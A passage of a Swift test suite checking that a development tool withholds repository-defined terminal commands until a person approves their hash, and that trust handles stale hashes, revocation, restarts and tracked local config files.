        let changed = try await f.manager.projectTrust(ProjectTarget(projectID: project.id))
        #expect(changed.state == .changed)
        #expect(changed.hash != hash)
        await #expect(throws: ProtocolError.self) { try await f.manager.openTerminal(openParams(session, preset: "build")) }

        // Approving a stale hash is refused; approving the shown one works; revoking returns to untrusted.
        await #expect(throws: ProtocolError(code: .invalidRequest, message: "snout's commands changed since they were shown; review them again")) {
            try await f.manager.setProjectTrust(SetTrustParams(projectID: project.id, hash: hash))
        }
        _ = try await f.manager.setProjectTrust(SetTrustParams(projectID: project.id, hash: changed.hash))
        #expect(try await f.manager.projectTrust(ProjectTarget(projectID: project.id)).state == .trusted)
        let revoked = try await f.manager.setProjectTrust(SetTrustParams(projectID: project.id, hash: nil))
        #expect(revoked.trustedConfigHash == nil)
        #expect(try await f.manager.projectTrust(ProjectTarget(projectID: project.id)).state == .untrusted)
        await f.terminals.shutdown()
    }

    @Test func trustSurvivesARestartAndIsPublishedAsAProjectEvent() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        try writeRepoConfig(f, #"{"env": {"A": "1"}}"#)
        let project = try await f.manager.addProject(path: f.repo.path)
        var events = f.hub.subscribe().makeAsyncIterator()
        let hash = try #require(try await f.manager.projectTrust(ProjectTarget(projectID: project.id)).hash)
        _ = try await f.manager.setProjectTrust(SetTrustParams(projectID: project.id, hash: hash))

        let event = try #require(await events.next())
        guard case let .projectUpserted(published) = event.event else { Issue.record("expected project.upserted"); return }
        #expect(published.trustedConfigHash == hash)

        let reloaded = StateStore(paths: f.paths, hub: EventHub())
        _ = try await reloaded.load()
        #expect(await reloaded.project(project.id)?.trustedConfigHash == hash)
    }

    @Test func aProjectWithoutCommandsHasNothingToTrustAndTrustOfAnUnknownProjectIsNotFound() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let project = try await f.manager.addProject(path: f.repo.path)
        let status = try await f.manager.projectTrust(ProjectTarget(projectID: project.id))
        #expect(status.state == .noCommands && status.hash == nil && status.items.isEmpty)
        await #expect(throws: ProtocolError(code: .invalidRequest, message: "snout's commands changed since they were shown; review them again")) {
            try await f.manager.setProjectTrust(SetTrustParams(projectID: project.id, hash: "made-up"))
        }
        let unknown = ProjectID(host: ManagerFixture.host, local: "nope")
        await #expect(throws: ProtocolError.self) { try await f.manager.projectTrust(ProjectTarget(projectID: unknown)) }
        await #expect(throws: ProtocolError.self) { try await f.manager.setProjectTrust(SetTrustParams(projectID: unknown, hash: nil)) }
    }

    /// A `.percolator.local.json` git tracks came from the repo, so its terminal commands wait for trust like
    /// `.percolator.json`'s; an untracked one runs once the daemon wrote it or the person approved it (#517).
    @Test func aTrackedLocalFileCannotAddTerminalCommandsUntilTrusted() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        try GitFixture.write(#"{"terminals": [{"name": "build", "command": "make"}]}"#, to: ".percolator.local.json", in: f.repo)
        let project = try await f.manager.addProject(path: f.repo.path)
        let session = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "main", workspace: .root)).session

        // Untracked but not written by the daemon (#517): listed and refused until approved, under the local pin.
        let untracked = try await f.manager.projectTrust(ProjectTarget(projectID: project.id))
        #expect(untracked.state == .untrusted)
        await #expect(throws: ProtocolError.self) { try await f.manager.openTerminal(openParams(session, preset: "build")) }
        let pinned = try await f.manager.setProjectTrust(SetTrustParams(projectID: project.id, hash: untracked.hash))
        #expect(pinned.trustedLocalHash != nil && pinned.trustedConfigHash == nil)
        #expect(try await f.manager.openTerminal(openParams(session, preset: "build")).command == "make")

        // Committed: the repo's now, so the local pin no longer covers it; refused until approved.
        try await GitFixture.commitAll("local config", in: f.repo)
        let tracked = try await f.manager.projectTrust(ProjectTarget(projectID: project.id))
        #expect(tracked.state == .untrusted)
        #expect(tracked.items == [TrustItem(file: ".percolator.local.json", key: "terminals.build.command", value: "make")])
        await #expect(throws: ProtocolError.self) { try await f.manager.openTerminal(openParams(session, preset: "build")) }

        let hash = try #require(tracked.hash)
        _ = try await f.manager.setProjectTrust(SetTrustParams(projectID: project.id, hash: hash))
        #expect(try await f.manager.openTerminal(openParams(session, preset: "build")).command == "make")
        await f.terminals.shutdown()
    }
}
